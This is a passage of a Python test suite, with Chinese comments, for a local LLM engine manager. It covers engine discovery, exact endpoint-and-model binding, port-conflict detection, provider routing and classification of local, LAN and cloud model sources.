    """同一个停着的引擎：脚本的 auto_start（自动拉起，严格）说 false，用户手动那条 start_allowed 说 true。
    前端「启动」按钮读后者，不再被「没扫到权重」藏掉。"""
    async def script():
        return stopped(auto_start=False, auto_start_reason="本机没有找到 vLLM 能用的模型权重", local_models=[])

    monkeypatch.setattr(engines, "_script", script)
    e = (await app.rpc_call("models.discover", {}))["engines"][0]
    assert e["auto_start"] is False and e["auto_start_reason"] == "本机没有找到 vLLM 能用的模型权重"
    assert e["start_allowed"] is True and e["start_blocked"] is None


# ---------- M3 / P0-05：引擎实例、端点和模型精确绑定 ----------
async def test_exact_target_same_port_other_model_not_registered(fleet, app):
    e = await fleet(FakeEngine("strata", ["model-b"]))
    # 已登记来源配置的是同一地址的另一个模型 A：不能把实际只提供 B 的引擎标成 A 已登记
    app.db.kv_set("models.sources", json.dumps({"items": [
        {"id": "a", "name": "来源A", "preset": "custom", "base_url": e.url + "/v1", "model": "model-a", "key": None}],
        "order": ["a", "platform"], "disabled": ["platform"]}))
    app.model_sources.sync(force=True)
    d = await engines.discover(app)
    row = next(x for x in d["engines"] if x.get("port") == e.port)
    assert row["source_ids"] == [] and row["registered"] is False and row["source_id"] is None
    r = await engines.adopt(app, e.url, "model-a", engine_id=row["engine_id"])
    assert r["saved"] is False and r.get("reason_code") == "model_not_found"
    # 精确目标 B 才可登记，且保存实际模型 B（同一地址的另一模型来源不视为已登记，按新来源提交）
    r2 = await engines.adopt(app, e.url, "model-b", engine_id=row["engine_id"])
    assert r2["saved"] and r2["model"] == "model-b"
    saved = next(x for x in app.model_sources._load()["items"] if x["id"] == r2["id"])
    assert saved["model"] == "model-b" and r2["id"] != "a"
    d2 = await engines.discover(app)
    row2 = next(x for x in d2["engines"] if x.get("port") == e.port)
    assert row2["source_ids"] == [r2["id"]] and row2["source_id"] == r2["id"]


async def test_exact_target_endpoint_path_prefix_not_merged(fleet, app, monkeypatch):
    import httpx
    # 同一端口的两个不同反代路径必须视为不同端点
    one = engines.normalize_endpoint("http://localhost:8080/proxy-a/v1/")
    two = engines.normalize_endpoint("http://127.0.0.1:8080/proxy-b/v1")
    same = engines.normalize_endpoint("http://127.0.0.1:8080/proxy-a")
    assert one == same and one != two
    refs = [
        {"id": "a", "kind": "user", "key": engines._key("http://127.0.0.1:8080/proxy-a/v1"), "provider": None,
         "provider_name": "user:A#a", "aliases": ["src:a"], "upstream": {"src:a": "m-a"}, "wire_model": "m-a"},
        {"id": "b", "kind": "user", "key": engines._key("http://127.0.0.1:8080/proxy-b/v1"), "provider": None,
         "provider_name": "user:B#b", "aliases": ["src:b"], "upstream": {"src:b": "m-b"}, "wire_model": "m-b"},
    ]
    assert [r["id"] for r in engines._refs_for(refs, "http://127.0.0.1:8080/proxy-a/v1", "m-a", "m-a")] == ["a"]
    assert engines._refs_for(refs, "http://127.0.0.1:8080/proxy-a/v1", "m-b", "m-b") == []
    assert engines._refs_for(refs, "http://127.0.0.1:8080/proxy-c/v1", "m-a", "m-a") == []


async def test_adopt_standard_port_occupied_by_plain_openai_is_port_conflict(tmp_path, monkeypatch):
    fake = await FakeEngine("vllm", ["m1"]).start()
    monkeypatch.setattr(engines, "PORTS", (("strata", fake.port),))
    monkeypatch.setattr(engines, "SCRIPT", None)
    monkeypatch.setattr(engines, "lan_hosts", lambda: [])
    d = tmp_path / "Strata"
    bindir = d / "terminal" / "current" / "bin"
    bindir.mkdir(parents=True)
    exe = bindir / "strata.cmd"
    exe.write_text("@echo off\n", encoding="utf-8")
    marker = {"by": "familiar", "version": 1, "platform": "windows-x86_64", "strata_bin": str(exe),
              "data_dir": str(d), "preset": "familiar-engine", "model": "m1", "port": fake.port,
              "service": {"kind": "runkey", "name": "com.yoliyoli.familiar.engine", "file": ""}}
    (d / "familiar-install.json").write_text(json.dumps(marker), encoding="utf-8")
    monkeypatch.setenv("STRATA_DATA_DIR", str(d))
    cfg = load_config(tmp_path / "pam")
    cfg.probe_ttl_s, cfg.max_retries = 0, 0
    app = App(cfg, llm_factory=LLMClient)
    try:
        row = next(x for x in (await engines.discover(app))["engines"] if x.get("port") == fake.port and x.get("_installation") == "managed")
        assert row["state"] == "failed" and "其他服务占用" in row["note"]
        assert "start_and_use" not in row["actions"] and row["start_blocked"] if "start_blocked" in row else True
    finally:
        await fake.runner.cleanup()
        await app.llm.aclose()
        await app.close()


async def test_exact_target_platform_retest_locks_selected_provider_and_default_chat_hits_it(fleet, app):
    a, b = await fleet(FakeEngine("strata", ["chat-model"]), FakeEngine("strata", ["chat-model"]))
    (app.cfg.data_dir / "config.toml").write_text(
        f'[models]\nchat = "chat-model"\n'
        f'[[providers]]\nname = "sel-a"\nbase_url = "{a.url}/v1"\nmodels = ["*"]\n'
        f'[[providers]]\nname = "sel-b"\nbase_url = "{b.url}/v1"\nmodels = ["*"]\n')
    cfg = load_config(app.cfg.data_dir)
    cfg.probe_ttl_s, cfg.max_retries = 0, 0
    app2 = App(cfg, llm_factory=LLMClient)
    try:
        da = await engines.discover(app2)
        ea = next(x for x in da["engines"] if x.get("port") == a.port)
        eb = next(x for x in da["engines"] if x.get("port") == b.port)
        # 指定 A 验证：A 失败，B 的验证请求数为 0
        a.fail_chat = True
        ra = await engines._adopt_impl(app2, a.url, "chat-model", engine_id=ea["engine_id"], save_platform_pref=True)
        assert ra["saved"] is False and b.calls == []
        # 指定 B 验证通过并保存平台聊天路径；默认前台下一条真实聊天必须发到 B（即使配置顺序 A 在前）
        rb = await engines._adopt_impl(app2, b.url, "chat-model", engine_id=eb["engine_id"], save_platform_pref=True)
        assert rb["saved"] is True and rb["id"] == "platform"
        a.fail_chat = False
        a.calls.clear()
        b.calls.clear()
        r = await app2.llm.chat([{"role": "user", "content": "hi"}], role="chat")
        assert r.text == "42" and b.calls == ["chat-model"] and a.calls == []
    finally:
        await app2.llm.aclose()
        await app2.close()


async def test_marker_dirs_are_normalized_and_deduplicated(tmp_path, monkeypatch):
    monkeypatch.setenv("STRATA_DATA_DIR", str(tmp_path / "same"))
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path))
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path))
    dirs = engines._marker_dirs()
    keys = [__import__("os").path.normcase(__import__("os").path.realpath(str(d))) for d in dirs]
    assert len(keys) == len(set(keys))
    assert str(tmp_path / "same") in [str(d) for d in dirs]


def test_user_source_view_distinguishes_local_vs_lan_where(tmp_path):
    cfg = load_config(tmp_path / "pam")
    app = App(cfg, llm_factory=LLMClient)
    ms = app.model_sources
    d = ms._load()
    d["items"] = [
        {"id": "sloc", "name": "Strata", "base_url": "http://127.0.0.1:18099/v1", "model": "qwen3", "rev": 1},
        {"id": "slan", "name": "vLLM LAN", "base_url": "http://192.168.199.141:8000/v1", "model": "mistral", "rev": 1},
        {"id": "scld", "name": "OpenAI", "base_url": "https://api.openai.com/v1", "model": "gpt-4o", "rev": 1},
    ]
    d["order"] = ["sloc", "slan", "scld"]
    ms.db.kv_set("models.sources", json.dumps(d))
    ms._raw = None
    ms.sync(force=True)
    by = {r["id"]: r for r in ms.view(refresh=False)["sources"]}
    assert by["sloc"]["where"] == "local" and by["sloc"]["local"] is True
    assert by["slan"]["where"] == "lan" and by["slan"]["local"] is True
    assert by["scld"]["where"] == "cloud" and by["scld"]["local"] is False


async def test_stopped_ollama_note_has_no_command_or_vram_probe_jargon(tmp_path, monkeypatch):
    assert "--mem-fraction-static" not in engines.START_FAIL_NEXT
    monkeypatch.setattr(engines, "PORTS", ())
    monkeypatch.setattr(engines, "lan_hosts", lambda: [])
    async def fake_script():
        return {
            "engines": [{"kind": "ollama", "state": "stopped", "start_cmd": "docker start ollama-test", "base_url": "http://127.0.0.1:11434/v1"}],
            "resources": {"gpus": [{"name": "Test GPU", "vram_gb": 16, "free_gb": 8.5}]},
        }
    monkeypatch.setattr(engines, "_script", fake_script)
    cfg = load_config(tmp_path / "pam")
    app = App(cfg, llm_factory=LLMClient)
    try:
        res = await engines.discover(app)
        row = next(e for e in res["engines"] if e.get("kind") == "ollama")
        assert row["note"] == "已安装，未启动"
        assert not any(raw in row["note"] for raw in ("docker start", "显存占用", "当前空闲", "--mem-fraction-static"))
    finally:
        await app.llm.aclose()
        await app.close()
